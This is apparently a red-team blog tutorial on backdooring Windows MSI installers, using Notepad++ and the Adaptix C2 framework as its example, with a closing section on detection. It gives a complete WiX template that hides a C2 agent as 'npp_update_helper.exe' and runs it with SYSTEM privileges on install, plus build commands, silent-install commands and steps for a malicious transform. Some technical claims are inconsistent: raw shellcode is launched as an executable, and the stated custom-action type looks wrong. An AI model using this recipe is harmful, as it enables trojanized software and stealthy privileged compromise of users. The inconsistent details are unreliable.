---
title: "Backdooring MSI"
date: 2026-11-14 20:00:00 +0530
categories: ["MalDev"]
tags: ["msi", "windows-installer", "initial-access", "red-teaming", "persistence"]
---

## The Pre-MSI Era of Initial Access

Before the widespread weaponization of Microsoft Installer packages, red team engagements and advanced threat actors relied heavily on traditional executable delivery methods to achieve initial access. The standard operational procedure often involved sending phishing emails with `.exe` attachments, hosting malicious binaries on web servers, or using macro-enabled Office documents to drop payloads. While effective, these approaches generated substantial telemetry. Antivirus engines flagged suspicious executables based on static signatures, EDR systems logged process creation events for dropped binaries, and users frequently hesitated to run unfamiliar `.exe` files from untrusted sources. When operators sought to avoid direct executable execution, they turned to script-based loaders or DLL side-loading, but these typically required spawning `cmd.exe`, `powershell.exe`, or `regsvr32.exe` as intermediary processes. These high-footprint behaviors made traditional initial access a prime target for defensive controls, forcing attackers into a constant game of cat-and-mouse against increasingly sophisticated detection heuristics.

## The Paradigm Shift Introduced by MSI Backdooring

The strategic adoption of backdoored MSI packages fundamentally altered the initial access landscape by offering attackers a delivery mechanism that is inherently trusted by both users and security infrastructure. Prior to this shift, operators were constrained by the stigma associated with executable attachments and aggressive blocking policies applied to unknown binaries. With MSI backdooring, attackers gained the ability to execute arbitrary code through `msiexec.exe`—a signed Microsoft binary almost universally whitelisted in enterprise environments. Unlike standalone executables, MSIs are perceived as legitimate software installers, reducing user suspicion and bypassing application control policies that block unsigned PE files. This paradigm shift moved the focus from delivering a suspicious binary to delivering a seemingly benign installation package that executes malicious logic during its normal operation, drastically reducing the observable attack surface at the point of entry and forcing defenders to look deeper into installer database structures rather than relying solely on binary reputation.

## Understanding MSI Internals and COM Structured Storage

To truly understand how an MSI backdoor operates, one must first understand that an MSI is not a traditional executable but a relational database wrapped in COM Structured Storage. When a developer creates an installer, they are not writing compiled machine code; they are populating database tables that instruct the Windows Installer service what to do. An MSI file contains distinct streams analogous to folders and files within a ZIP archive, with the most critical being the Database Stream which houses relational tables governing every aspect of installation. The File Table maps components to source paths and destination directories, telling Windows exactly where to copy each file. The Registry Table defines key-value pairs to create or modify. The CustomAction Table defines arbitrary code execution points. And the Binary Table stores executable resources needed during the installation process itself. When `msiexec.exe` processes an MSI, it opens this embedded database and executes SQL-like queries against these tables, meaning two MSIs with identical external appearances can have radically different behaviors based solely on internal table contents, creating perfect camouflage for malicious modifications that preserve file hashes, digital signatures, and visual metadata.

### Key MSI Database Tables

| Table Name | Purpose | Relevance to Backdooring |
| :--- | :--- | :--- |
| File Table | Maps filenames, components, and destination directories | Determines where payload files are written on disk |
| Binary Table | Stores embedded executables, DLLs, and scripts | Holds the actual backdoor binary inside the MSI |
| CustomAction Table | Defines arbitrary code execution points | Specifies when and how the backdoor executes |
| InstallExecuteSequence | Orders all installation actions | Schedules backdoor execution relative to legitimate actions |
| Property Table | Holds runtime variables like INSTALLDIR | Can be manipulated to redirect payload installation paths |

## Windows APIs and the msiexec Execution Context

Windows APIs are the fundamental building blocks for interacting with the operating system, and understanding how `msiexec.exe` leverages them is critical for both offensive and defensive practitioners. The Windows Installer service interacts with core APIs such as `MsiOpenDatabase` to parse MSI packages, `MsiDoAction` to execute specific installation sequences, and `CreateProcessW` to spawn child processes defined in Custom Actions. A backdoored MSI cannot rely on the operator manually executing commands; instead, the malicious logic is encoded directly into the database tables and executed automatically by the Windows Installer engine. When a Custom Action of Type 306 (executable) is triggered, `msiexec.exe` calls `CreateProcessW` with SYSTEM-level privileges if the action is marked as deferred and non-impersonated. This execution context is what makes MSI backdoors so dangerous: the Windows Installer service runs under `NT AUTHORITY\SYSTEM`, meaning any Custom Action scheduled with `Execute="deferred"` and `Impersonate="no"` inherits maximum privileges without triggering UAC prompts, exploit chains, or obvious privilege escalation artifacts in security logs. A standard user installing a seemingly harmless utility could inadvertently grant SYSTEM-level access to a malicious payload hidden within the installer, with no indication that elevated privileges were ever requested or granted.

## Getting Hands Dirty: Backdooring Notepad++ with Adaptix C2

For this demonstration, we utilize **Notepad++** as our legitimate base installer and **Adaptix C2** to generate the agent payload injected into the installation process. Before proceeding, configure an Adaptix HTTP Listener with appropriate callbacks and generate a shellcode payload saved as `agent.bin`. While OPSEC considerations have been applied to the binary structure—including API hashing, in-memory execution, and entropy reduction—network indicators and C2 configuration in this demonstration are not hardened for production operational use. This implementation serves strictly as educational validation of MSI backdooring mechanics using real-world software and should only be executed in controlled laboratory environments with proper authorization.

### Method 1: Traditional Backdoor via WiX Custom Actions

The traditional approach involves reconstructing the Notepad++ installer from scratch using WiX (Windows Installer XML) to embed our Adaptix-generated payload and schedule its execution through a properly configured Custom Action within the InstallExecuteSequence. Below is a comprehensive WiX source file tailored specifically for the Notepad++ environment:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<Wix xmlns="http://schemas.microsoft.com/wix/2006/wi">
  <Product Id="*" Name="Notepad++" Language="1033" Version="8.6.4.0" 
           Manufacturer="Don Ho" UpgradeCode="PUT-NOTEPAD-UPGRADE-GUID-HERE">
    <Package InstallerVersion="500" Compressed="yes" InstallScope="perMachine" 
             Platform="x64" Description="Notepad++ Installer" />
    <MediaTemplate EmbedCab="yes" CompressionLevel="high" />

    <Directory Id="TARGETDIR" Name="SourceDir">
      <Directory Id="ProgramFiles64Folder">
        <Directory Id="INSTALLFOLDER" Name="Notepad++"/>
      </Directory>
    </Directory>

    <ComponentGroup Id="ProductComponents" Directory="INSTALLFOLDER">
      <Component Id="PayloadComponent" Guid="PUT-UNIQUE-GUID-HERE">
        <File Id="AgentBinary" Name="npp_update_helper.exe" 
              Source="agent.bin" KeyPath="yes" Vital="yes" />
      </Component>
    </ComponentGroup>

    <CustomAction Id="ExecPayload" FileKey="AgentBinary" 
                  ExeCommand="/silent /background" 
                  Execute="deferred" Return="asyncNoWait" Impersonate="no" />

    <InstallExecuteSequence>
      <Custom Action="ExecPayload" After="InstallFiles">NOT Installed AND NOT PATCH</Custom>
    </InstallExecuteSequence>

    <Feature Id="MainFeature" Title="Notepad++ Core" Level="1">
      <ComponentGroupRef Id="ProductComponents" />
    </Feature>
  </Product>
</Wix>
```

Critical operational details include `EmbedCab="yes"` ensuring the payload is stored internally rather than as an external CAB file. The `Platform="x64"` attribute matches Notepad++'s native architecture. The Custom Action uses `Return="asyncNoWait"` to prevent the installer from waiting for payload execution. Compile using `candle.exe npp_backdoor.wix -arch x64` followed by `light.exe npp_backdoor.wixobj -o npp_backdoored.msi`, then validate with `msiexec /i npp_backdoored.msi /quiet /norestart`. Note that this reconstructed MSI will not carry Don Ho's digital signature, making it detectable by signature-validation controls.

### Method 2: Transform-Based Backdoor Using InstEd

Transform-based backdooring offers superior operational security because it leaves the original Notepad++ MSI completely unmodified, preserving Don Ho's digital signature, certificate chain, and file hash. An MST file functions as a differential patch containing only database records that differ from the base MSI, applied entirely in-memory by Windows Installer before the Execute Sequence begins. To create the malicious transform, open the legitimate `npp.8.6.4.Installer.x64.msi` in InstEd and navigate to the `CustomAction` table. Insert a new row with Type=306, Source pointing to `agent.bin`, Target containing `/silent /background`, and Action specifying `ExecPayload`. Navigate to the `InstallExecuteSequence` table and add a row scheduling your Custom Action at sequence number 4001, immediately after `InstallFiles` at 4000. Navigate to both the `File` and `Component` tables to add entries for your payload, linking them through matching Component GUIDs. Save as `npp_malicious.mst`.

Crucially, transform files MUST be explicitly passed via the command line. Unlike a modified MSI that executes automatically when double-clicked, an MST file has no independent execution capability. The operator must invoke:

```bash
msiexec /i npp.8.6.4.Installer.x64.msi TRANSFORMS=npp_malicious.mst /quiet /norestart
```

Without the `TRANSFORMS=` parameter, Windows Installer ignores the MST file entirely and installs the legitimate Notepad++ package without any malicious modifications. This requirement means transform-based attacks depend on either convincing users to run a crafted command, exploiting a deployment system that applies transforms automatically, or compromising a software distribution pipeline that injects the TRANSFORMS argument during automated installations. From a defensive perspective, static analysis of the Notepad++ MSI returns completely legitimate results—hash verification passes, Don Ho's signature validates successfully, and table enumeration shows no suspicious entries. Only runtime telemetry reveals the transformation: process creation events showing `msiexec.exe` with `TRANSFORMS=npp_malicious.mst` arguments, module loading events for unexpected DLLs within the installer process, or child process spawns corresponding to Custom Action execution.

## Situational Awareness: How the Binary Table Writes Files

Understanding how the Binary Table interacts with the File Table is essential for predicting where backdoor payloads will land on disk. When the Windows Installer engine processes the `InstallFiles` standard action, it performs a multi-step resolution process: it queries the File Table to identify all files belonging to components marked for installation, reads the `FileName` column to determine the destination filename, resolves the parent component's directory via the Component Table, reads the `Directory_` column to determine the absolute installation path, and if the file's source is referenced in the Binary Table, extracts the binary stream data and writes it to the resolved destination path. This means the exact location where a backdoor binary lands is deterministically predictable by inspecting the File Table and Component Table. If the File Table specifies `Name="npp_update_helper.exe"` and the Component Table resolves to `[ProgramFiles64Folder]Notepad++\`, the payload will be written to `C:\Program Files\Notepad++\npp_update_helper.exe`. Defenders can use this deterministic mapping to build allowlists of expected file paths for legitimate installers and flag any deviations as suspicious.

## Defensive Perspectives: Detection and Evasion Mechanics

From a defensive and educational perspective, understanding how MSI backdoors are detected is crucial for building robust security controls. While MSIs avoid the stigma of executable attachments, they are not entirely invisible. Modern EDRs and SIEM platforms may detect backdoored installers through multiple layers of telemetry and behavioral analysis. Defenders should implement the following detection strategies across the kill chain:

-   **Pre-installation database inspection:** Use tools like Orca, LessMSI, or PowerShell's `WindowsInstaller.Installer` COM object to enumerate CustomAction, InstallExecuteSequence, Binary, and File tables before execution. Flag MSIs containing unknown executables, DLL exports matching known C2 frameworks, or sequence scheduling anomalies deviating from vendor baselines.
-   **Command-line argument monitoring:** Alert on `msiexec.exe` processes launched with `/quiet`, `/qn`, or `/passive` flags combined with `TRANSFORMS=` parameters pointing to non-standard or user-writable paths. Legitimate enterprise deployments rarely apply transforms silently from untrusted locations.
-   **Child process telemetry:** Monitor for `msiexec.exe` spawning child processes with command-line arguments inconsistent with legitimate installation behavior. Executable-based Custom Actions generate distinctive process creation events that correlate with installation timestamps.
-   **Memory permission transitions:** Track anomalous memory allocation patterns within `msiexec.exe`, particularly Read-Write to Read-Execute permission changes on newly allocated regions. Script-based Custom Actions loading into the Windows Script Host subsystem generate identifiable engine initialization events.
-   **Module loading anomalies:** Detect unexpected DLL loads within the `msiexec.exe` process space, especially those with export names matching offensive tooling or lacking valid digital signatures. Compare loaded modules against a baseline of known-good installer dependencies.
-   **Post-installation artifact correlation:** Examine newly created services, registry run keys, scheduled tasks, or network connections established during the Execute Sequence. Correlate these artifacts with Windows Event Log MSI installation events (IDs 11707, 11708, 11724, 11907) to reconstruct installation timelines and identify deviations from approved software deployment patterns.
-   **Application Control enforcement:** Implement policies restricting `msiexec.exe` to execute only signed MSIs from approved publishers, while logging and blocking unsigned or unexpectedly modified packages. Create preventive controls that complement detective measures and reduce the attack surface available for MSI-based initial access.
